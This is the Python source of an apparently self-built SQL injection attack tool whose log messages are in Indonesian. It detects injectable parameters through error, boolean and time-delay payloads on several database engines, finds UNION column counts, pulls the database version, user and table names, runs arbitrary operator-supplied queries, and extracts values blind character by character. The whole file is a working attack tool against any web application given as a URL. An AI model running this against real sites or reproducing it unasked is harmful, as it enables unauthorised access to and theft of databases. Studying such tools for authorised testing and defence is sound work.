#!/usr/bin/env python3
"""offensive-sqli - SQL injection operator.

Error-based detection, UNION column discovery, UNION data extraction, blind
boolean binary search, time-based confirmation, and DBMS fingerprinting.
Non-destructive: SELECT only. No DROP/UPDATE/INSERT is ever generated.
"""
import argparse
import os
import re
import sys
import urllib.parse

ROOT = os.path.abspath(os.path.join(os.path.dirname(__file__), *([".."] * 4)))
sys.path.insert(0, os.path.join(ROOT, "tools", "lib"))
from mred import log, net

ERRORS = {
    "mysql": ["you have an error in your sql syntax", "check the manual that corresponds",
              "mysql_fetch", "supplied argument is not a valid mysql", "warning: mysql"],
    "postgres": ["pg_query()", "postgresql", "unterminated quoted string",
                 "syntax error at or near", "invalid input syntax"],
    "mssql": ["unclosed quotation mark", "microsoft ole db provider", "incorrect syntax near",
              "odbc sql server driver", "sqlserver jdbc"],
    "oracle": ["ora-00933", "ora-01756", "ora-00907", "quoted string not properly terminated"],
    "sqlite": ["sqlite3::", "sqlite error", "no such column", "unrecognized token"],
}

TIME_TPL = {
    "mysql": "' AND SLEEP({t})-- -",
    "postgres": "'||pg_sleep({t})-- -",
    "mssql": "'; WAITFOR DELAY '0:0:{t}'-- -",
    "oracle": "' AND 1=dbms_pipe.receive_message(('a'),{t})-- -",
}

BOOL_TPL = {
    "mysql": ("' AND 1=1-- -", "' AND 1=2-- -"),
    "postgres": ("' AND 1=1-- -", "' AND 1=2-- -"),
    "mssql": ("' AND 1=1-- -", "' AND 1=2-- -"),
}


def base_url(url):
    return url.split("?")[0]


def params_of(url):
    return dict(urllib.parse.parse_qsl(url.split("?", 1)[1])) if "?" in url else {}


def inject(url, params, payload, pname=None):
    q = dict(params)
    for k in ([pname] if pname else q):
        q[k] = payload
    return base_url(url) + "?" + urllib.parse.urlencode(q, safe="'\"()%*/-+=,.;:")


def dbs_in(text):
    low = text.lower()
    return [db for db, sigs in ERRORS.items() if any(s in low for s in sigs)]


def detect(url, params, timeout):
    log.info("fase 1 - deteksi (error based)")
    probes = ["'", "''", "')", '"', "\\", "'-- -", "';-- -"]
    for pname in params:
        for pl in probes:
            r = net.get(inject(url, params, pl, pname), timeout=timeout)
            hit = dbs_in(r.text)
            if hit:
                log.ok(f"error-based: param={pname} payload={pl!r} dbms={hit[0]}")
                return {"param": pname, "dbms": hit[0], "vector": "error", "payload": pl}
    log.info("fase 2 - boolean")
    for pname in params:
        t, f = BOOL_TPL["mysql"]
        t = t.replace("1=1", "1=1")
        r1 = net.get(inject(url, params, t, pname), timeout=timeout)
        r2 = net.get(inject(url, params, f, pname), timeout=timeout)
        if r1.status and r2.status and abs(r1.length - r2.length) > 24:
            log.ok(f"boolean-based: param={pname} diff={abs(r1.length - r2.length)}b")
            return {"param": pname, "dbms": "mysql", "vector": "boolean"}
    log.info("fase 3 - time based")
    for pname in params:
        for db, tpl in TIME_TPL.items():
            pl = tpl.format(t=4)
            r = net.get(inject(url, params, pl, pname), timeout=timeout + 6)
            if r.status and r.elapsed >= 3.2:
                r2 = net.get(inject(url, params, pl, pname), timeout=timeout + 6)
                if r2.elapsed >= 3.2:
                    log.ok(f"time-based: param={pname} dbms={db} {r2.elapsed:.1f}s")
                    return {"param": pname, "dbms": db, "vector": "time"}
    log.warn("nol indikator injection")
    return None


def find_columns(url, params, pname, dbms, timeout, max_cols=12):
    log.info("cari jumlah kolom (ORDER BY)")
    for n in range(1, max_cols + 1):
        pl = f"' ORDER BY {n}-- -" if dbms != "mssql" else f"' ORDER BY {n}-- -"
        r = net.get(inject(url, params, pl, pname), timeout=timeout)
        if r.status is None:
            continue
        if r.status >= 500 or dbs_in(r.text):
            good = n - 1
            if good:
                log.ok(f"kolom = {good}")
            return good
    log.info("ORDER BY gagal, coba UNION NULL")
    for n in range(1, max_cols + 1):
        pl = "' UNION SELECT " + ",".join(["NULL"] * n) + "-- -"
        r = net.get(inject(url, params, pl, pname), timeout=timeout)
        if r.status and r.status < 500 and not dbs_in(r.text):
            log.ok(f"kolom = {n}")
            return n
    return 0


def union_query(url, params, pname, cols, query, timeout):
    """Place the query in the first visible column, pad the rest with NULL."""
    pl = "' UNION SELECT " + f"({query})," + ",".join(["NULL"] * (cols - 1)) + "-- -"
    r = net.get(inject(url, params, pl, pname), timeout=timeout)
    return r


def extract_text(body, baseline_text):
    """Keep only the part of the body that was not in the baseline page."""
    if not baseline_text:
        return body[:4000]
    lines = []
    for line in body.splitlines():
        s = line.strip()
        if s and s not in baseline_text:
            lines.append(s)
    return "\n".join(lines)[:6000]


def blind_len(url, params, pname, expr, timeout, hi=64):
    lo = 0
    while lo < hi:
        mid = (lo + hi) // 2
        pl = f"' AND (SELECT LENGTH(({expr})))>{mid}-- -"
        r = net.get(inject(url, params, pl, pname), timeout=timeout)
        base = net.get(inject(url, params, "' AND 1=1-- -", pname), timeout=timeout)
        f = net.get(inject(url, params, "' AND 1=2-- -", pname), timeout=timeout)
        if not base.status:
            return 0
        if abs(r.length - base.length) < abs(r.length - f.length):
            lo = mid + 1
        else:
            hi = mid
    return lo


def blind_char(url, params, pname, expr, pos, timeout):
    lo, hi = 32, 126
    while lo < hi:
        mid = (lo + hi) // 2
        pl = f"' AND ASCII(SUBSTRING(({expr}),{pos},1))>{mid}-- -"
        r = net.get(inject(url, params, pl, pname), timeout=timeout)
        base = net.get(inject(url, params, "' AND 1=1-- -", pname), timeout=timeout)
        f = net.get(inject(url, params, "' AND 1=2-- -", pname), timeout=timeout)
        if not base.status:
            return ""
        if abs(r.length - base.length) < abs(r.length - f.length):
            lo = mid + 1
        else:
            hi = mid
    return chr(lo)


def blind_dump(url, params, pname, expr, timeout, max_len=32):
    log.info(f"blind dump: {expr}")
    n = blind_len(url, params, pname, expr, timeout, max_len)
    out = []
    for pos in range(1, n + 1):
        c = blind_char(url, params, pname, expr, pos, timeout)
        out.append(c)
        print(f"\r    {''.join(out)}", end="", flush=True)
    print()
    return "".join(out)


def run(a):
    url = a.url
    if "?" not in url:
        log.err("URL wajib punya query string: https://t/item?id=1")
        return 1
    params = params_of(url)
    log.banner(f"sqli {base_url(url)} param={list(params)}")

    found = detect(url, params, a.timeout)
    if not found:
        return 1
    pname, dbms = found["param"], found["dbms"]

    if a.evidence:
        log.evidence(a.evidence, "sqli.jsonl", {"target": url, **found})

    cols = find_columns(url, params, pname, dbms, a.timeout)
    if cols:
        base_r = net.get(url, timeout=a.timeout)
        queries = {
            "version": "SELECT version()",
            "user": "SELECT current_user()" if dbms == "mysql" else "SELECT current_user",
            "database": "SELECT database()" if dbms == "mysql" else "SELECT current_database()",
        }
        for label, q in queries.items():
            try:
                r = union_query(url, params, pname, cols, q, a.timeout)
                txt = extract_text(r.text, base_r.text)
                if txt.strip():
                    log.ok(f"{label}: {txt.strip()[:120]}")
                    if a.evidence:
                        log.evidence(a.evidence, "sqli.jsonl", {"target": url, "field": label,
                                                                "value": txt.strip()[:500]})
            except Exception as e:
                log.warn(f"{label}: {e}")

        if a.dump or a.query:
            tables_q = ("SELECT GROUP_CONCAT(table_name SEPARATOR 0x3a) FROM "
                        "information_schema.tables WHERE table_schema=database()")
            q = a.query or tables_q
            r = union_query(url, params, pname, cols, q, a.timeout)
            data = extract_text(r.text, base_r.text)
            log.ok("hasil dump:")
            print(data)
            if a.evidence:
                log.save(a.evidence, "sqli-dump.txt", data)
    else:
        log.warn("UNION tidak tersedia; mode blind")
        if a.blind_expr:
            val = blind_dump(url, params, pname, a.blind_expr, a.timeout)
            log.ok(f"{a.blind_expr} = {val}")
    return 0


def add_args(p):
    p.add_argument("url")
    p.add_argument("--dump", action="store_true", help="enumerasi tabel via UNION")
    p.add_argument("--query", default="", help="query SQL utuh untuk dieksekusi via UNION")
    p.add_argument("--blind-expr", default="", help="ekspresi SQL untuk blind dump")
    p.add_argument("--timeout", type=float, default=15)
    p.add_argument("--evidence", default="")


if __name__ == "__main__":
    ap = argparse.ArgumentParser(prog="offensive_sqli", description=__doc__)
    add_args(ap)
    sys.exit(run(ap.parse_args()))
